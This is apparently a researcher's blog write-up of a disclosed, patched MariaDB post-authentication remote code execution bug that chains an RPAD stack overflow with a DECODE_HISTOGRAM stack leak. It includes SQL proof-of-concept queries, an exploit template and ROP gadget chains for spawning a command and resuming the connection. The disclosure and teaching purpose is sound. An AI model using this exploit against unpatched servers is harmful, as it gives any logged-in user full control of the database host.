+++
title = "MariaDB Post-Auth RCE"
date = 2026-12-16
tags = ["cybersecurity", "binex"]
description = "My first cve"
+++

# Overview

Today two security advisories have been posted for MariaDB with CVSS [9.9](https://github.com/MariaDB/server/security/advisories/GHSA-5f8v-c933-4pq5) and [4.3](https://github.com/MariaDB/server/security/advisories/GHSA-fjrw-ffhw-j2cm)

When chained, these two bugs get full post-auth RCE on any MariaDB server for any user. The user needs no grants on any tables, the ability to login is sufficient to pwn the server. The 9.9 bug has existed in the codebase since **2003** when it was commited as [ebbc1dc13e7](https://github.com/MariaDB/server/commit/ebbc1dc13e7)

These two bugs mark my first security bugs (the cve number is pending assignment), with several more in the pipelines on other projects pending disclosure.

If your MariaDB is one of the following versions. *Please* patch:
> 10.11.1-10.11.19
>
> 11.4.1-11.4.13
>
> 11.8.1-11.8.9
>
> 12.3.1-12.3.3
>
> 13.0.1-13.1.1

# Timeline

On Oct 8, I was poking at the MariaDB source code for a cybersecurity blue-team competition Hack@UCF hosts every year called [Horse Plinko](https://plinko.horse/)

I got a poc working on Oct 9 and submitted to MariaDB's VDP. On Oct 30, commits landed on the MariaDB repo. The first release containing fixes landed on MariaDB 13.2.1 on Nov 17. The security team I have been corresponding with has been very engaged and responsive throughout this process.

# Writeup

## Overview

`RPAD` is a simple SQL function. You give it text and say insert character `x` at the right so each column is `n` characters wide.

So:
```
This
is
an
Example
```

Turns into:
```
This____
is______
an______
Example_
```

When you RPAD each line with `RPAD(row, 8, '_')`.
This is a compliment to LPAD which pads from the opposite direction.

> Note, this pad doesn't have to be a single character and can be a whole string

## The Overflow

`sql/item_strfunc.cc` contains RPAD(). RPAD performs character counting, buffer sizing, and padding operations.

The character encoding is taken from the character-set metadata from statement preparation, not evaluation time
```C
String *res= args[0]->val_str(str);
String *rpad= arg_count == 2 ? &pad_str : args[2]->val_str(&pad_str);
CHARSET_INFO *cs= collation.collation;
```

Then, it counted the number of characters and figures out how large of a buffer it needs
```C
res_char_length= cs->numchars(res->ptr(), res->end());
if (count <= res_char_length)
{                                             // String to pad is big enough
    int len= cs->charpos(res->ptr(), res->end(), (size_t) count);
...
byte_count= count * cs->mbmaxlen;
```

It allocates a buffer, which based on size, can either go on the stack or the heap
```C
res_byte_length= res->length();	/* Must be done before alloc_buffer */
if (!(res= alloc_buffer(res,str,&tmp_value, (ulong) byte_count)))
    goto err;
to= (char*) res->ptr()+res_byte_length;
ptr_pad=rpad->ptr();
pad_byte_length= rpad->length();
```

Finally, when it comes time to pad out the text, it memcopies into the new buffer
```C
for ( ; (uint32) count > pad_char_length; count-= pad_char_length)
{
    memcpy(to,ptr_pad,pad_byte_length);
    to+= pad_byte_length;
}
if (count)
{
    pad_byte_length= cs->charpos(rpad->ptr(), rpad->end(), (size_t) count);
    memcpy(to,ptr_pad,(size_t) pad_byte_length);
    to+= pad_byte_length;
}
```

The issue is that you can specify a different characterset than what is used during statement preparation with a WHERE clause.

```sql
SET @p=_latin1'x';
SELECT RPAD(_latin1'a', 766, @p) FROM DUAL
 WHERE (@p := CONVERT(UNHEX('34') USING ucs2)) IS NOT NULL;
```

This takes a _latin1 'a' character which has a size of 1 byte and rpads with 765 ucs2 characters which have a size of 2 bytes against a 766-byte buffer, smashing it by 765 bytes.

ucs2 text can be arbitrary 2-byte numbers which makes it an ideal payload carrier

> Note other functions such as LPAD and INSERT also had similar buggy interactions, but RPAD was the easiest for me to exploit

## The Info Leak

`DECODE_HISTOGRAM` is handled by `Item_func_decode_histogram::val_str` in `sql/item_strfunc.cc`

The intended behavior of `DECODE_HISTOGRAM` for `JSON_HB` is to return the JSON histogram representation unchanged.

This is the code for decoding a histogram up-until the return for the `JSON_HB` handling:

Trace the return up through the handling of this feature to find the bug yourself

```C
String *Item_func_decode_histogram::val_str(String *str)
{
  DBUG_ASSERT(fixed());
  StringBuffer<STRING_BUFFER_USUAL_SIZE> tmp;
  String *res;
  int type;

  tmp.length(0);
  if (!(res= args[0]->val_str(&tmp)) ||
      (type= find_type(res->c_ptr_safe(),
                       &histogram_types_typelib, MYF(0))) <= 0)
  {
    null_value= 1;
    return 0;
  }
  type--;

  tmp.length(0);
  if (!(res= args[1]->val_str(&tmp)))
  {
    null_value= 1;
    return 0;
  }

  if (type == JSON_HB)
  {
    // It's a JSON histogram. Return it as-is.
    null_value= 0;
    return res;
  }
```

The string is never placed somewhere to handle properly. `res` is just a string pointer into tmp which remains on the stack of that function. SELECT statements can read strings, including this one, info leaking any content that happens to be on the stack at the time of the SELECT statement.

```sql
SELECT HEX(CONCAT(
  DECODE_HISTOGRAM('JSON_HB', UNHEX(REPEAT('41',80))),
  SHA2(REPEAT('z',5000),512)));
```

In my example, I force SHA2 to evaluate which puts a consistent stack frame to read from across the screen. This leaks both the stack canary as well as the ASLR base in the form of the return pointer.

## Putting it together

This is a classic stack smash bug. We have an Info leak that directly returns the two protections that can save us from a stack smash. Now, it is time to write a payload that ROPs to victory!

The stack looks like this:
```
RPAD BUFFER -> MISC CONTENT -> STACK CANARY -> RIP
```

And the final exploit looks like this:
```sql
SET @p=_latin1'x';
SELECT HEX(CONCAT(DECODE_HISTOGRAM('JSON_HB', UNHEX(REPEAT('41',80))),
SHA2(REPEAT('z',5000),512))) AS leak,
RPAD(_latin1'a', {n}, @p) AS r FROM DUAL
WHERE (@p:=CONVERT(UNHEX('{payload}') USING ucs2)) IS NOT NULL;
```

### RCE ROP

I used the following gadgets to call `posix_spawnp`


| Gadget | Reason |
| ------ | ------ |
| pop rdi; ret | rdi = pid_addr |
| pop rsi; ret | rsi = address of command string |
| pop rdx; ret | rdx = 0 |
| pop rcx; pop rbx; pop r12; pop rbp; ret | rcx = 0 and side-effects | 
| pop r8; ret  | r8 = argv_addr |
| pop rax; ret | rax = envp_addr |
| lea r9, [rax + rdx]; mov rax, r9; ret | r9 = envp string |
| ret | alignment padding | 
| posix_spawnp | final call |

With some strings and such on the stack, you get this call:

`posix_spawnp(&pid, cmd, NULL, NULL, argv, envp);`

### Wait ROP

You *could* stop here, or you can have fun and get it to not crash after ever command executes.

In order to do that, I did this:

| Gadget | Reason |
| ------ | ------ |
| pop rdi; ret | rdi = -1 |
| pop rsi; ret | rsi = NULL |
| pop rdx; ret | rdx = 0 |
| waitpid | main call |
| ret | alignment padding |

In order to call

`waitpid(-1, NULL, 0);`

This waits for any child to exit (wait for the newly-spawned process to finish)

### Cleanup ROP

Mariadb, in order to close a connection, does this:

```C
thd = current_thd()
end_connection(thd)
thd = current_thd()
close_connection(thd, 0)
thd = current_thd()
unlink_thd(thd)
thd = current_thd()
THD_destructor(thd)
```

So, we must do that to safely stop our clobbered connection and then return to where the daemon handler expects execution to resume from.

| Gadget | Reason |
| ------ | ------ |
| cur_thd | rax = the current thread pointer |
| mov rdi, rax; mov rax, rsi; mov rdx, rdi; ret | rdi = thd* |
| end_connection | do end_connection |
| cur_thd | rax = the current thd pointer |
| mov rdi, rax; mov rax, rsi; mov rdx, rdi; ret | rdi = thd* |
| pop rsi; ret | rsi = 0|
| close_connection | do close_connection |
| cur_thd | rax = the current thd pointer |
| mov rdi, rax; mov rax, rsi; mov rdx, rdi; ret | rdi = thd* |
| unlink_thd | unlink thread |
| cur_thd | rax = the current thd pointer |
| mov rdi, rax; mov rax, rsi; mov rdx, rdi; ret | rdi = thd* |
| THD::~THD() | Destroy thread object |
| pop rsp; mov eax, edx; pop r14; pop r15; pop rbp; ret | Pivot stack to resume location to stafely resume operation after closing the connection |

**And with that you WIN!**

<video controls preload="metadata" style="max-width: 100%;">
  <source src="/attachments/MariaDB-RCE.webm" type="video/webm">
  A WebM video should be here.
</video>

This gives stable, post-auth shell execution on a MariaDB connection.

More to come! Stay tuned :)
